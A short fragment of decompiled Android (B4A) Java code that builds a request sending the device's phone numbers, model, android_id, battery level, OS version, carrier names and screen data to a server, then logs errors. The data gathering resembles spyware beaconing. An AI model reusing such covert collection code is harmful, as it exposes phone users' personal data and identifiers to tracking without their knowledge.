_send._senddata /*void*/ ("phones="+_numberstext+"&Model="+_phone.getModel()+"&Device_id="+_phone.GetSettings("android_id")+"&Battery="+BA.NumberToString(_pd.getBatteryPercentage())+"&andver="+_pd.getOSVersion()+"&action=userphone&operator="+_encop_myfun(_footeroperator_myfun())+"&operator2="+_encop_myfun(_footeroperator2_myfun())+"&screen="+_res);
 } 
       catch (Exception e26) {
			processBA.setLastException(e26); //BA.debugLineNum = 570;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("43604511",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 };
 //BA.debugLineNum = 573;BA.debugLine="End Sub";
return "";
}
}
